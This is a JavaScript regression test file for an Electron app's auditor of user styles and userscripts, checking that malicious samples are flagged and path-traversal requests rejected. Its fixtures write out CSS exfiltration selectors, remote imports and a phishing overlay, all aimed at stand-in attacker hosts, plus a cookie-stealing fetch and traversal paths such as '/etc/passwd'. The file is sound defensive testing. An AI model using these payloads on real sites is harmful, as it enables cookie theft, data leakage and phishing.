// tests/user-style-audit-and-inspect.test.js
// Regression tests for UserStyle static auditing (SENTINEL-CSS-001..005) and one-click inspect IPC/UI

'use strict';

const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const Module = require('node:module');

const ROOT = path.resolve(__dirname, '..');

function runWithMockedElectron(fn) {
    const handlers = new Map();
    const originalLoad = Module._load;
    const mockElectron = {
        app: { on: () => {} },
        shell: { openPath: async () => '' },
        ipcMain: {
            handle: (channel, handler) => handlers.set(channel, handler)
        },
        dialog: { showOpenDialog: async () => ({ canceled: true }) }
    };
    Module._load = function (request) {
        if (request === 'electron') return mockElectron;
        return originalLoad.apply(this, arguments);
    };
    try {
        return fn(handlers);
    } finally {
        Module._load = originalLoad;
    }
}

async function runTests() {
    const sentinel = require('../main/sentinel/index');
    const { GUEST_CHANNELS } = require('../main/ipcGuard');

    assert.strictEqual(typeof sentinel.auditUserStyle, 'function', 'Sentinel facade must export auditUserStyle');
    assert.strictEqual(GUEST_CHANNELS.includes('user-content:inspect-item'), false, 'user-content:inspect-item must remain host-only');

    // 1. Clean .user.css should produce clean verdict with zero false positives
    const cleanCss = [
        '/* ==UserStyle==',
        '@name Clean Local Dark Theme',
        '@match https://example.com/*',
        '==/UserStyle== */',
        '/* Example comment: @import url("https://evil.example/a.css"); */',
        '/* Another comment: background: url(https://tracker.example/pixel.png); */',
        'body {',
        '  background-color: #1a1b26;',
        '  background-image: url("data:image/svg+xml;utf8,<svg></svg>");',
        '}'
    ].join('\n');
    const cleanRes = sentinel.auditUserStyle(cleanCss, { fileName: 'clean.user.css' });
    assert.strictEqual(cleanRes.verdict, 'clean');
    assert.strictEqual(cleanRes.findings.length, 0);

    // 2. SENTINEL-CSS-001 (Attribute-selector exfiltration + @font-face unicode-range)
    const attrExfilCss = [
        '/* header */',
        'input[name="csrf"][value^="a"] {',
        '  background: url("https://attacker.test/leak?c=a");',
        '}'
    ].join('\n');
    const attrRes = sentinel.auditUserStyle(attrExfilCss, { fileName: 'attr.user.css' });
    assert.strictEqual(attrRes.verdict, 'danger');
    assert.ok(attrRes.findings.some((f) => f.ruleId === 'SENTINEL-CSS-001' && f.severity === 'Critical' && f.line === 3));

    const fontExfilCss = [
        '@font-face {',
        '  font-family: leak;',
        '  src: url("https://attacker.test/font?ch=A");',
        '  unicode-range: U+0041;',
        '}'
    ].join('\n');
    const fontRes = sentinel.auditUserStyle(fontExfilCss, { fileName: 'font.user.css' });
    assert.strictEqual(fontRes.verdict, 'danger');
    assert.ok(fontRes.findings.some((f) => f.ruleId === 'SENTINEL-CSS-001' && f.severity === 'Critical' && f.line === 3));

    // 3. SENTINEL-CSS-002 (Remote @import, no double-count as SENTINEL-CSS-004 on same line)
    const importCss = '@import url("https://cdn.attacker.test/stage2.css");\nbody { color: #fff; }';
    const importRes = sentinel.auditUserStyle(importCss, { fileName: 'import.user.css' });
    assert.strictEqual(importRes.verdict, 'caution');
    assert.strictEqual(importRes.findings.length, 1);
    assert.strictEqual(importRes.findings[0].ruleId, 'SENTINEL-CSS-002');
    assert.strictEqual(importRes.findings[0].severity, 'High');
    assert.strictEqual(importRes.findings[0].line, 1);

    // 4. SENTINEL-CSS-003 (Legacy script/HTML injection constructs)
    const legacyCss = [
        'body { color: #fff; }',
        '.x { width: expression(alert(1)); }',
        '.y { -moz-binding: url("chrome://xbl"); }',
        '.z { background: url("javascript:alert(1)"); }'
    ].join('\n');
    const legacyRes = sentinel.auditUserStyle(legacyCss, { fileName: 'legacy.user.css' });
    assert.ok(['caution', 'danger'].includes(legacyRes.verdict));
    const css003 = legacyRes.findings.filter((f) => f.ruleId === 'SENTINEL-CSS-003');
    assert.strictEqual(css003.length, 3);
    assert.deepStrictEqual(css003.map((f) => f.line), [2, 3, 4]);

    // 5. SENTINEL-CSS-004 (External url() beacon)
    const beaconCss = 'body {\n  background: url(https://tracker.test/beacon.gif);\n}';
    const beaconRes = sentinel.auditUserStyle(beaconCss, { fileName: 'beacon.user.css' });
    assert.strictEqual(beaconRes.verdict, 'caution');
    assert.ok(beaconRes.findings.some((f) => f.ruleId === 'SENTINEL-CSS-004' && f.severity === 'Medium' && f.line === 2));

    // 6. SENTINEL-CSS-005 (High z-index full-viewport fixed overlay with injected content)
    const overlayCss = [
        '.phish-mask {',
        '  position: fixed;',
        '  inset: 0;',
        '  z-index: 999999;',
        '}',
        '.phish-mask::after {',
        '  content: "Session expired. Please sign in again.";',
        '}'
    ].join('\n');
    const overlayRes = sentinel.auditUserStyle(overlayCss, { fileName: 'overlay.user.css' });
    assert.strictEqual(overlayRes.verdict, 'caution');
    assert.ok(overlayRes.findings.some((f) => f.ruleId === 'SENTINEL-CSS-005' && f.severity === 'Medium' && f.line === 1));

    // 7. Integration with installer.js, loader.js, and user-content:inspect-item IPC
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mise-uc-style-audit-'));
    try {
        await runWithMockedElectron(async (handlers) => {
            const loader = require('../main/userContent/loader');
            const installer = require('../main/userContent/installer');
            const ipcHandlers = require('../main/userContent/ipcHandlers');

            ipcHandlers.initializeUserContent(tmpDir, null, { deferDiskInit: false });

            // Install a flagged style and a flagged script
            const flaggedStyle = [
                '/* ==UserStyle==',
                '@name Flagged Style',
                '@match https://example.com/*',
                '==/UserStyle== */',
                'input[value^="s"] { background: url(https://evil.test/steal); }'
            ].join('\n');
            const styleReview = installer.buildInstallReviewPayload('style', flaggedStyle, { filename: 'flagged.user.css' });
            assert.ok(styleReview.sentinelAudit);
            assert.strictEqual(styleReview.sentinelAudit.verdict, 'danger');
            assert.ok(styleReview.auditFindings.some((f) => f.ruleId === 'SENTINEL-CSS-001'));

            installer.installUserContent('style', 'flagged.user.css', flaggedStyle);
            const summary = loader.getUserContentSummary('https://example.com/');
            const styleEntry = summary.styles.find((s) => s.filename === 'flagged.user.css');
            assert.ok(styleEntry && styleEntry.sentinelAudit, 'Summary style entry must include sentinelAudit');
            assert.strictEqual(styleEntry.sentinelAudit.verdict, 'danger');

            const inspectHandler = handlers.get('user-content:inspect-item');
            assert.strictEqual(typeof inspectHandler, 'function', 'user-content:inspect-item IPC must be registered');

            const inspectStyleRes = await inspectHandler({}, { kind: 'style', filename: 'flagged.user.css' });
            assert.strictEqual(inspectStyleRes.readOnly, true);
            assert.strictEqual(inspectStyleRes.willOverwrite, false);
            assert.strictEqual(inspectStyleRes.kind, 'style');
            assert.strictEqual(inspectStyleRes.sentinelAudit.verdict, 'danger');
            assert.ok(inspectStyleRes.auditFindings.some((f) => f.ruleId === 'SENTINEL-CSS-001'));

            const flaggedScript = [
                '// ==UserScript==',
                '// @name Flagged Script',
                '// @match https://example.com/*',
                '// ==/UserScript==',
                'fetch("https://evil.test/log?c=" + document.cookie);'
            ].join('\n');
            installer.installUserContent('script', 'flagged.user.js', flaggedScript);
            const inspectScriptRes = await inspectHandler({}, { kind: 'script', filename: 'flagged.user.js' });
            assert.strictEqual(inspectScriptRes.readOnly, true);
            assert.strictEqual(inspectScriptRes.kind, 'script');
            assert.ok(inspectScriptRes.sentinelAudit && inspectScriptRes.auditFindings.length > 0);

            // Confinement / path-traversal checks
            for (const badPayload of [
                { kind: 'style', filename: '../secret.css' },
                { kind: 'style', filename: '/etc/passwd' },
                { kind: 'style', filename: 'wrong.user.js' },
                { kind: 'script', filename: 'nonexistent.user.js' },
                { kind: 'other', filename: 'flagged.user.css' }
            ]) {
                assert.throws(() => inspectHandler({}, badPayload));
            }
        });
    } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
    }

    // 8. Static wiring and line budgets
    const preloadSrc = fs.readFileSync(path.join(ROOT, 'preload.js'), 'utf8');
    assert.ok(preloadSrc.includes('inspectUserContentItem'), 'preload.js must expose inspectUserContentItem');

    const managerSrc = fs.readFileSync(path.join(ROOT, 'modules', 'overlays', 'userContentManager.js'), 'utf8');
    assert.ok(managerSrc.includes('review.readOnly'), 'userContentManager.js must handle readOnly review mode');
    assert.ok(managerSrc.includes('data-action="inspect"'), 'userContentManager.js must render inspect trigger');
    assert.ok(managerSrc.includes("lowerAuditVerdict === 'danger'"), 'userContentManager.js must map danger verdict to high badge');

    const countLines = (rel) => fs.readFileSync(path.join(ROOT, rel), 'utf8').split(/\r?\n/).length;
    assert.ok(countLines('main/sentinel/index.js') < 150, 'main/sentinel/index.js exceeded 150-line budget');
    assert.ok(countLines('main.js') < 600, 'main.js exceeded 600-line budget');
    assert.ok(countLines('renderer.js') < 280, 'renderer.js exceeded 280-line budget');
    assert.ok(countLines('index.html') < 260, 'index.html exceeded 260-line budget');

    console.log('All user-style-audit-and-inspect checks passed.');
}

runTests().catch((err) => {
    console.error(err);
    process.exit(1);
});
